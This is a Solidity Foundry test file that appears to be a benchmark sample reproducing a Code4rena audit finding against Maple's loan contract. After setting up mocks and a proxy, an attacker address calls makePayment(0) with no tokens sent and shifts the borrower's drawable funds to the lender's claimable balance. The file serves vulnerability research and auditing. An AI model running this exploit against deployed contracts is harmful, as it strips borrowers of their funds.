// SPDX-License-Identifier: MIT
// sample_id: ac_code4rena/2021-12-maple__H1
// Bug: MapleLoan.makePayment(uint256) lacks access control, allowing any caller (such as the lender) to trigger a payment using the borrower's _drawableFunds.
// Test: An unauthorized attacker/lender calls makePayment(0) on a newly funded loan, moving borrower's drawableFunds into lender's claimableFunds and advancing the payment schedule.
pragma solidity ^0.8.7;

import "forge-std/Test.sol";
import "../../contracts/code4rena/2021-12-maple/H1_MapleLoan.sol";

contract MockERC20 {
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        return true;
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        require(balanceOf[msg.sender] >= amount, "bal");
        balanceOf[msg.sender] -= amount;
        balanceOf[to] += amount;
        return true;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        require(balanceOf[from] >= amount, "bal");
        require(allowance[from][msg.sender] >= amount, "allow");
        allowance[from][msg.sender] -= amount;
        balanceOf[from] -= amount;
        balanceOf[to] += amount;
        return true;
    }
}

contract MockGlobals {
    bool public protocolPaused;
}

contract MockFactory {
    address public mapleGlobals;
    constructor(address globals_) {
        mapleGlobals = globals_;
    }
    function initLoan(address loan, address migrator, bytes calldata data) external {
        MapleLoan(loan).migrate(migrator, data);
    }
}

contract LoanMigrator is MapleLoanInternals {
    function init(
        address borrower_,
        address[2] memory assets_,
        uint256[3] memory termDetails_,
        uint256[3] memory amounts_,
        uint256[4] memory rates_
    ) external {
        _initialize(borrower_, assets_, termDetails_, amounts_, rates_);
    }
}

contract SimpleMapleProxy {
    bytes32 private constant FACTORY_SLOT = bytes32(0x7a45a402e4cb6e08ebc196f20f66d5d30e67285a2a8aa80503fa409e727a4af1);
    bytes32 private constant IMPLEMENTATION_SLOT = bytes32(0x360894a13ba1a3210667c828492db98dca3e2076cc3735a920a3ca505d382bbc);

    constructor(address impl_, address factory_) {
        bytes32 fSlot = FACTORY_SLOT;
        bytes32 iSlot = IMPLEMENTATION_SLOT;
        assembly {
            sstore(fSlot, factory_)
            sstore(iSlot, impl_)
        }
    }

    fallback() external payable {
        bytes32 iSlot = IMPLEMENTATION_SLOT;
        assembly {
            let impl := sload(iSlot)
            calldatacopy(0, 0, calldatasize())
            let ok := delegatecall(gas(), impl, 0, calldatasize(), 0, 0)
            returndatacopy(0, 0, returndatasize())
            switch ok
            case 0 { revert(0, returndatasize()) }
            default { return(0, returndatasize()) }
        }
    }
}

contract MockLender {
    uint256 public treasuryFee = 0;
    uint256 public investorFee = 0;
    address public mapleTreasury = address(0x1111);
    address public poolDelegate = address(0x2222);
}

contract MapleLoanPoCTest is Test {
    MapleLoan loan;
    MockERC20 fundsAsset;
    MockERC20 collateralAsset;
    MockGlobals globals;
    MockFactory factory;
    MockLender lender;

    address borrower = address(0xB0B);
    address attacker = address(0xBAD);

    function setUp() public {
        fundsAsset = new MockERC20();
        collateralAsset = new MockERC20();
        globals = new MockGlobals();
        factory = new MockFactory(address(globals));
        lender = new MockLender();

        MapleLoan impl = new MapleLoan();
        SimpleMapleProxy proxy = new SimpleMapleProxy(address(impl), address(factory));
        loan = MapleLoan(address(proxy));

        LoanMigrator migrator = new LoanMigrator();
        bytes memory initData = abi.encodeWithSelector(
            LoanMigrator.init.selector,
            borrower,
            [address(collateralAsset), address(fundsAsset)],
            [uint256(7 days), uint256(30 days), uint256(4)],
            [uint256(1000e18), uint256(1000e18), uint256(0)],
            [uint256(1e17), uint256(0), uint256(0), uint256(0)]
        );
        factory.initLoan(address(loan), address(migrator), initData);

        // Fund the loan with 1000e18 fundsAsset
        fundsAsset.mint(address(this), 1000e18);
        fundsAsset.approve(address(loan), 1000e18);
        loan.fundLoan(address(lender), 1000e18);
    }

    function test_makePayment_drainsDrawableFundsToClaimable() public {
        uint256 drawableBefore = loan.drawableFunds();
        uint256 claimableBefore = loan.claimableFunds();
        uint256 paymentsBefore = loan.paymentsRemaining();
        assertEq(drawableBefore, 1000e18);
        assertEq(claimableBefore, 0);
        assertEq(paymentsBefore, 4);

        // Unauthorized attacker calls makePayment(0) without transferring any tokens
        vm.prank(attacker);
        (uint256 principalPaid, uint256 interestPaid) = loan.makePayment(0);

        uint256 totalPaid = principalPaid + interestPaid;
        assertGt(totalPaid, 0);
        assertEq(loan.drawableFunds(), drawableBefore - totalPaid);
        assertEq(loan.claimableFunds(), claimableBefore + totalPaid);
        assertEq(loan.paymentsRemaining(), paymentsBefore - 1);
    }
}
